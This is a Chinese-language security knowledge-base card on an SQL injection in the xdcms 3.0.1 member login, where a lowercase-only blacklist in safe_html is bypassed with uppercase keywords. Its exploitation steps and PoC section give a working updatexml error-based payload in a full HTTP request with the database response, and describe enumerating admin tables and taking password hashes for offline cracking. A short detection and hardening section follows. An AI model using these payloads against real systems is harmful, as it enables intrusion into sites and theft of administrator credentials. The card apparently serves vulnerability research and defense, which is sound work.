---
id: web-generic-sqli-xdcms-safe-html-blacklist-case-bypass-error-injection
title: xdcms 3.0.1 会员登录 safe_html 黑名单大小写绕过：username 单引号逃逸 + updatexml 报错注入读出 admin 表
type: scenario
domain: web
path: web/generic/sqli
technique: xdcms-safe-html-blacklist-case-bypass-error-injection
tags:
- sqli
- error-based
- php
- cms
- blacklist-bypass
- updatexml
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V935
  verified_at: '2026-11-17T23:59:55+08:00'
  notes: '已对照原文与截图05核对：safe_html 小写黑名单无/i、login_save 单引号拼 SQL、Burp 实测 payload username=ss'' or updatexml(...like ''xdcms''...# 与回显 XPATH syntax error: ''~c_admin,c_admin_group,c_block,c...'' 完全一致；响应中可见 c_member 表与前缀 c_；PHP 5.6.9/Windows 由截图09 phpinfo 佐证。与 beescms 双写报错卡等为 related 非同链，dedup_review 成立。CMS 版本为审计对象版本，按既有 CMS 卡惯例不设 affected_versions。未实测复现。'
url: /docs/web/generic/sqli/web-generic-sqli-xdcms-safe-html-blacklist-case-bypass-error-injection/
draft: false
kb_aliases:
- xdcms 登录 SQL 注入
- safe_html 绕过
- safe_html 大小写绕过
- xdcms updatexml 报错注入
- login_save 注入
- xdcms 3.0.1 注入
---

## 一句话结论

xdcms 3.0.1 的会员登录接口 `index.php?m=member&f=login_save` 只对 `username`/`password` 调用 `safe_html()` 过滤：该函数用小写黑名单正则 `select|insert | update | and | ... | union | from | where | ...` 做 `preg_replace` 且未加 `/i`，单引号、括号、逗号、`#` 未被过滤；把 `username` 用 `'` 逃逸后，以大写关键字绕过黑名单、用 `like` 代替被过滤的 `=`，即可用 `updatexml(1,concat(0x7e,(SELECT ...),0x7e),1)` 报错注入并回显查询结果，读出 `c_admin` 等管理员表信息。

## 原理

- **过滤函数本身不严谨**：`safe_html($str)` 用 `preg_replace('/select|insert | update | and | in | on | left | joins | delete |\%|\=|\/\*|\*|\.\.\/|\.\/| union | from | where | group | into |load_file|outfile/','',$str)` 删除黑名单词，再 `htmlspecialchars`。正则全为小写且无 `/i`：`SELECT`、`FROM`、`WHERE`、`UnIoN` 等大小写变体不在匹配范围，等于只阻挡了原样小写写法。
- **被过滤字符的替代**：`=` 被过滤，可用 `like 'xdcms'`；`%` 被过滤，不能用 LIKE 通配符但精确字符串仍可；`*`、`/*` 被过滤，不能用注释或 `select *`，但可枚举列名/表名并调函数。
- **未过滤的关键字符**：单引号 `'`、括号 `()`、逗号 `,`、`#`（MySQL 行注释）均保留，足以构造完整注入。
- **注入点**：`login_save()` 中 `$username = safe_html($_POST['username']);` 后直接拼入 `select * from ".DB_PRE."member where \`username\`='$username'`，值位于单引号内，闭合即逃逸；同一函数里的 `$password` 同样只经 `safe_html`，但登录校验先 `num_rows($sql)==0` 判断用户存在，所以 `username` 上的注入在第一条 SQL 就执行并报错。
- **报错回显**：页面开启报错提示（原文环境），`updatexml()` 的第二个参数必须是合法 XPath，`concat(0x7e,(子查询),0x7e)` 把它变成非法 XPath，MySQL 抛错时把拼接串（含子查询结果）带进错误信息；由于 MySQL 5.1+ 都支持 `updatexml`，无需联合查询即可一次性回显。
- **过滤覆盖面**：项目里很多位置全局替换调用 `safe_html`，但并非处处可注入——部分入口同时套用了 `safe_replace()`（删单引号/双引号/分号/花括号/反斜杠、`%27`/`%2527`、`*`）或 `intval`，单引号被删后无法逃逸；`login_save` 没有这层保护，才成立。

## 触发条件

- xdcms 3.0.1（PHP + MySQL，原文测试于 PHP 5.6.9 / Windows）。
- 目标暴露会员登录接口 `POST /index.php?m=member&f=login_save`，且该入口未额外套用 `safe_replace`/`intval`。
- MySQL 支持 `updatexml`（5.1+），页面 `display_errors` 开启（报错回显注入；若关闭则需换盲注）。

## 利用步骤

1. 确认入口与参数：`m=member&f=login_save`，POST `username`/`password`；先发普通凭据观察返回（`user_pass_empty`/`member_not_exist`/`password_error`）。
2. 构造闭合：`username=ss' and '1'='1` 验证单引号可逃逸（`=` 被过滤，实际用 `like` 或 `<>` 组合的等价写法验证）。
3. 报错注入枚举表名：`username=ss' or updatexml(1,concat(0x7e,(SELECT GROUP_concat(table_name) FROM information_schema.tables WHERE table_schema like 'xdcms'),0x7e),1)#`。
4. 按回显 `XPATH syntax error: '~c_admin,c_admin_group,...'` 取出表名，继续枚举 `c_admin` 的列名与账号密码哈希。
5. 密码为 `md5(md5($password))` 双层 MD5，带走哈希离线爆破或撞库；也可继续从其它表找可复用凭据。

## PoC

```http
POST /index.php?m=member&f=login_save HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 191

username=ss' or updatexml(1,concat(0x7e,(SELECT GROUP_concat(table_name) FROM information_schema.tables WHERE table_schema like 'xdcms'),0x7e),1)#&password=admin&submit=登录
```

```text
响应（原文实测）：
操作数据库失败XPATH syntax error: '~c_admin,c_admin_group,c_block,c_...'
```

- 大小写：`SELECT`/`FROM`/`WHERE`/`GROUP_concat` 中大写的部分正是为绕开小写黑名单。
- 若 `like` 的表名未知，可用 `database()` 回显当前库名，再 `information_schema.columns` 枚举。

## 变体与关联

- **同类黑名单绕过**：`safe_html` 只挡小写单词 → 大小写混合、`insert`/`update` 后带空格的特殊匹配（黑名单条目 `insert ` 末尾有空格，`insert/**/` 反而可能不被匹配）、用 `like` 替代 `=`、用 `#` 注释掉剩余 SQL。
- **其它注入点**：全局搜索 `safe_html` 调用处，凡"(1) 只经 `safe_html`、(2) 被单双引号包裹、(3) 拼进 SQL"三点同时满足的位置都可能注入；带 `safe_replace`/`intval` 的入口需另外找绕过。
- **关联卡**：`web-generic-sqli-beescms-login-blacklist-double-write-error-injection`（黑名单双写 + 报错注入的另一 CMS 案例）、`web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii`（大小写敏感黑名单）；本卡为 xdcms 特有代码与 payload 细节。

## 检测与防御

- **代码修复**：用参数化查询（PDO/预处理）替代字符串拼接；`safe_html` 这类输出去向 HTML 的函数不能当 SQL 过滤器；若必须黑名单，至少加 `/i` 并过滤引号，但黑名单本质不可靠。
- **检测**：请求体出现 `updatexml`/`extractvalue`/`concat(0x7e`、大小写混合的 `SeLeCt`、`or` 后接函数、`#` 截断等特征；数据库错误日志中出现 `XPATH syntax error` 即为强信号。
- **加固**：关闭生产环境 `display_errors`；数据库账号最小权限（禁 `information_schema` 读取的可另行限制）；登录失败统一提示，避免把 SQL 错误回显给用户。
